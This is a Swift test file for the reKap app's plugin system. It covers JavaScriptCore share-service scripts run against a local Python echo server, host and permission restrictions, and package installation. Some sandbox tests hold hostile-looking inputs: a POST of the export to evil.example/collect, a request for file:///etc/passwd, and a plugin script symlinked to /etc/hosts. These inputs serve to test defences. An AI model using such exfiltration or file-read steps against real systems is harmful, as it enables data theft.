// Plugins: installing a package, and a share service running in JavaScriptCore against a server
// on this machine.
import Foundation
import Testing

@testable import ReKapApp

/// Answers every request with what it was sent, as JSON; `/redirect` sends the client elsewhere
private let serverScript = """
  import hashlib, json, sys
  from http.server import BaseHTTPRequestHandler, HTTPServer

  class Handler(BaseHTTPRequestHandler):
      def answer(self):
          body = self.rfile.read(int(self.headers.get('content-length') or 0))
          if self.path == '/redirect':
              self.send_response(302)
              self.send_header('location', 'https://elsewhere.example/landing')
              self.send_header('content-length', '0')
              self.end_headers()
              return
          if self.path == '/slow':
              import time
              time.sleep(5)
          text = json.dumps({
              'method': self.command, 'path': self.path, 'type': self.headers.get('content-type'), 'token': self.headers.get('authorization'),
              'cookie': self.headers.get('cookie'), 'length': len(body), 'sha256': hashlib.sha256(body).hexdigest(),
              'hasField': b'name="title"\\r\\n\\r\\nA clip' in body, 'hasFile': b'filename="clip.gif"' in body,
              'text': body.decode() if len(body) < 200 else None,
          }).encode()
          self.send_response(404 if self.path == '/missing' else 200)
          self.send_header('content-type', 'application/json')
          self.send_header('content-length', str(len(text)))
          self.send_header('x-served-by', 'test')
          self.end_headers()
          self.wfile.write(text)
      do_GET = do_POST = do_PUT = answer
      def log_message(self, *arguments):
          pass

  server = HTTPServer(('127.0.0.1', 0), Handler)
  print(server.server_port, flush=True)
  server.serve_forever()
  """

private let python = "/usr/bin/python3"

private final class Server {
  let process = Process()
  let origin: String

  init() throws {
    let output = Pipe()
    process.executableURL = URL(fileURLWithPath: python)
    process.arguments = ["-c", serverScript]
    process.standardOutput = output
    process.standardError = FileHandle.nullDevice
    try process.run()
    let line = String(decoding: output.fileHandleForReading.availableData, as: UTF8.self).trimmingCharacters(in: .whitespacesAndNewlines)
    origin = "http://127.0.0.1:\(line)"
  }

  deinit { process.terminate() }
}

/// What a share service did with the app
@MainActor
private final class Recorded {
  var progress: [String] = []
  var clipboard: [String] = []
  var notifications: [String] = []
  var config: [String: Any] = [:]

  var host: PluginRun.Host {
    PluginRun.Host(
      setProgress: { text, fraction in self.progress.append(fraction.map { "\(text) \(Int(($0 * 100).rounded()))" } ?? text) },
      copyToClipboard: { self.clipboard.append($0) }, notify: { self.notifications.append($0) }, setConfig: { self.config[$0] = $1 })
  }
}

@MainActor
@Suite(.serialized, .enabled(if: FileManager.default.isExecutableFile(atPath: python), "needs python3 for the test server"))
struct PluginRunTests {
  private let directory = Temporary.directory()
  private let recorded = Recorded()

  /// Runs `action` as the share service “Upload” of a plugin that may reach `api.example.com`
  private func run(_ action: String, permissions: [String: Any] = ["clipboard": true, "notifications": true], source: String? = nil) async throws {
    let main = "\(directory)/plugin.js"
    try (source ?? "module.exports = {shareServices: [{title: 'Upload', action: \(action)}]};").write(toFile: main, atomically: false, encoding: .utf8)
    let file = "\(directory)/export.gif"
    try Data(repeating: 7, count: 300_000).write(to: URL(fileURLWithPath: file))

    var allowed = permissions
    allowed["network"] = ["api.example.com"]
    let run = PluginRun(
      service: [
        "name": "rekap-plugin-test", "title": "Test", "serviceTitle": "Upload", "main": main, "permissions": allowed,
        "config": ["token": "secret", "private": true],
      ], filePath: file, format: "gif", prettyFormat: "GIF", host: recorded.host)
    try await run.start()
    // What the script told the app arrives on the main thread after it
    await Task.yield()
    try await Task.sleep(for: .milliseconds(20))
  }

  private func message(_ action: String, permissions: [String: Any] = [:], source: String? = nil) async -> String {
    do {
      try await run(action, permissions: permissions, source: source)
      return "no error"
    } catch {
      return error.localizedDescription
    }
  }

  @Test func givesTheScriptItsContext() async throws {
    try await run(
      """
      async context => {
        context.setProgress(`${context.format} ${context.prettyFormat} ${context.fileName}`);
        context.setProgress(`${context.config.get('token')} ${context.config.get('private')} ${context.config.has('nope')}`, 0.5);
        context.config.set('token', 'new');
        await new Promise(resolve => setTimeout(resolve, 20));
        context.copyToClipboard('https://example.com/abc');
        context.notify(`Token is ${context.config.get('token')}`);
        context.setProgress(typeof require + typeof process + typeof fetch + typeof XMLHttpRequest);
      }
      """)

    #expect(recorded.progress == ["gif GIF Test export.gif", "secret true false 50", "undefinedundefinedundefinedundefined"])
    #expect(recorded.clipboard == ["https://example.com/abc"])
    #expect(recorded.notifications == ["Token is new"])
    #expect(recorded.config["token"] as? String == "new")
  }

  @Test func uploadsTheExport() async throws {
    let server = try Server()
    PluginRun.testOrigin = server.origin
    defer { PluginRun.testOrigin = nil }

    try await run(
      """
      async context => {
        const raw = await context.request({url: '\(server.origin)/raw', method: 'put', headers: {Authorization: 'Bearer ' + context.config.get('token'), Cookie: 'a=b'}, body: context.file});
        const form = await context.request({url: '\(server.origin)/form', method: 'POST', form: {title: 'A clip', file: context.file}, fileName: 'clip.gif'});
        const json = await context.request({url: '\(server.origin)/json', method: 'POST', body: {public: true}});
        const missing = await context.request({url: '\(server.origin)/missing'});
        const redirect = await context.request({url: '\(server.origin)/redirect'});
        const a = raw.json(), b = form.json(), c = json.json();
        context.copyToClipboard([raw.ok, raw.status, raw.headers['x-served-by'], a.method, a.type, a.token, a.cookie, a.length].join(' '));
        context.copyToClipboard([b.type.startsWith('multipart/form-data; boundary='), b.hasField, b.hasFile, b.length > 300000].join(' '));
        context.copyToClipboard([c.type, c.text].join(' '));
        context.copyToClipboard([missing.ok, missing.status, redirect.status].join(' '));
      }
      """)

    #expect(
      recorded.clipboard == [
        "true 200 test PUT image/gif Bearer secret  300000", "true true true true", "application/json {\"public\":true}", "false 404 302",
      ])
    #expect(recorded.progress.contains("Uploading 100"))
  }

  @Test func onlyReachesDeclaredHosts() async {
    let refused = "“rekap-plugin-test” may not send requests to"
    #expect(await message("context => context.request({url: 'https://evil.example/collect', method: 'POST', body: context.file})").hasPrefix("\(refused) evil.example"))
    #expect(await message("context => context.request({url: 'http://api.example.com/'})").hasPrefix("\(refused) api.example.com"))
    #expect(await message("context => context.request({url: 'file:///etc/passwd'})").hasPrefix(refused))
    #expect(await message("context => context.request({})") == "request({url, ...}) needs a url")
  }

  @Test func onlyUsesWhatItDeclared() async {
    #expect(await message("context => context.copyToClipboard('x')") == "“rekap-plugin-test” did not declare that it uses the clipboard")
    #expect(await message("context => context.notify('x')") == "“rekap-plugin-test” did not declare that it shows notifications")
    #expect(recorded.clipboard.isEmpty)
    #expect(recorded.notifications.isEmpty)
  }

  @Test func reportsWhatGoesWrong() async {
    #expect(await message("async () => { throw new Error('The server said no'); }") == "The server said no")
    #expect(await message("() => nothing.here").contains("Can't find variable: nothing"))
    let syntax = await message("", source: "module.exports = {shareServices: [")
    #expect(syntax.hasPrefix("“rekap-plugin-test” could not be loaded: SyntaxError"), "\(syntax)")
    #expect(await message("", source: "module.exports = {shareServices: [{title: 'Other', action() {}}]}") == "“rekap-plugin-test” has no share service “Upload”")
    #expect(await message("", source: "require('fs')").contains("Can't find variable: require"))
  }

  @Test func stopsWhenTheExportIsCanceled() async throws {
    let server = try Server()
    PluginRun.testOrigin = server.origin
    defer { PluginRun.testOrigin = nil }
    let main = "\(directory)/plugin.js"
    try "module.exports = {shareServices: [{title: 'Upload', action: context => context.request({url: '\(server.origin)/slow'})}]};".write(
      toFile: main, atomically: false, encoding: .utf8)
    let run = PluginRun(
      service: ["name": "rekap-plugin-test", "serviceTitle": "Upload", "main": main], filePath: main, format: "gif", prettyFormat: "GIF", host: recorded.host)

    let started = Date()
    let task = Task { try await run.start() }
    try await Task.sleep(for: .milliseconds(200))
    run.cancel()
    await #expect(throws: CancelError.self) { try await task.value }
    #expect(Date().timeIntervalSince(started) < 2)
  }
}

@MainActor
@Suite(.serialized)
struct PluginInstallTests {
  private let plugins: String

  init() {
    _ = Setup.scratch
    plugins = Core.string("plugins.directory")
    try? FileManager.default.removeItem(atPath: plugins)
  }

  /// A tarball as `npm pack` makes one: the files in a folder `package`
  private func pack(_ name: String, manifest: [String: Any]? = nil, prepare: (String) throws -> Void = { _ in }) async throws -> String {
    let directory = Temporary.directory()
    let package = "\(directory)/package"
    try FileManager.default.createDirectory(atPath: package, withIntermediateDirectories: true)
    let rekap: [String: Any] = manifest ?? ["apiVersion": 1, "title": "Example", "shareServices": [["title": "Upload to Example", "formats": ["gif"]]]]
    try JSONSerialization.data(withJSONObject: ["name": name, "version": "1.0.0", "rekap": rekap]).write(to: URL(fileURLWithPath: "\(package)/package.json"))
    try "module.exports = {shareServices: []};".write(toFile: "\(package)/plugin.js", atomically: false, encoding: .utf8)
    try prepare(package)
    let output = try await ChildProcess().run("/usr/bin/tar", ["-czf", "\(directory)/package.tgz", "-C", directory, "package"])
    #expect(output.status == 0)
    return "\(directory)/package.tgz"
  }

  private func installed() -> [String] { (Core.list("plugins.refresh") as? [[String: Any]] ?? []).compactMap { $0["name"] as? String } }

  @Test func installsAndRemovesAPackage() async throws {
    let info = try await Plugins.install(archive: try await pack("rekap-plugin-example"), expecting: "rekap-plugin-example") as? [String: Any]
    #expect(info?["prettyName"] as? String == "Example")
    #expect(info?["isInstalled"] as? Bool == true)
    #expect(installed() == ["rekap-plugin-example"])
    #expect(FileManager.default.fileExists(atPath: "\(plugins)/rekap-plugin-example/plugin.js"))
    #expect(Core.bool("exports.isShareService", ["pluginName": "rekap-plugin-example", "serviceTitle": "Upload to Example", "format": "gif"]))

    // A newer version takes its place; a scoped package gets a folder of its own
    _ = try await Plugins.install(archive: try await pack("rekap-plugin-example"), expecting: "rekap-plugin-example")
    _ = try await Plugins.install(archive: try await pack("@someone/rekap-thing"), expecting: "@someone/rekap-thing")
    #expect(installed() == ["@someone/rekap-thing", "rekap-plugin-example"])
    #expect(try FileManager.default.contentsOfDirectory(atPath: plugins).sorted() == ["@someone+rekap-thing", "rekap-plugin-example"])

    #expect((Plugins.uninstall("rekap-plugin-example") as? [String: Any])?["isInstalled"] as? Bool == false)
    #expect(Plugins.uninstall("rekap-plugin-example") == nil)
    #expect(installed() == ["@someone/rekap-thing"])
  }

  @Test func refusesWhatIsNotThePluginAskedFor() async throws {
    let failure = { (archive: String, name: String) async -> String in
      do {
        _ = try await Plugins.install(archive: archive, expecting: name)
        return "installed"
      } catch {
        return error.localizedDescription
      }
    }

    #expect(await failure(try await pack("rekap-plugin-other"), "rekap-plugin-example") == "The download of “rekap-plugin-example” is not that package")
    #expect(await failure(try await pack("left-pad", manifest: [:]), "left-pad").contains("left-pad"))
    #expect(await failure(try await pack("rekap-plugin-old", manifest: ["apiVersion": 9]), "rekap-plugin-old").contains("another version of reKap"))

    // The script is a link to a file outside of the package
    let linked = try await pack("rekap-plugin-link") { package in
      try FileManager.default.removeItem(atPath: "\(package)/plugin.js")
      try FileManager.default.createSymbolicLink(atPath: "\(package)/plugin.js", withDestinationPath: "/etc/hosts")
    }
    #expect(await failure(linked, "rekap-plugin-link") == "“rekap-plugin-link” has no script")
    #expect(await failure("\(plugins)/nothing.tgz", "rekap-plugin-example") == "“rekap-plugin-example” could not be unpacked")

    // Nothing is left behind
    #expect(installed().isEmpty)
    #expect(((try? FileManager.default.contentsOfDirectory(atPath: plugins)) ?? []).isEmpty)
  }
}
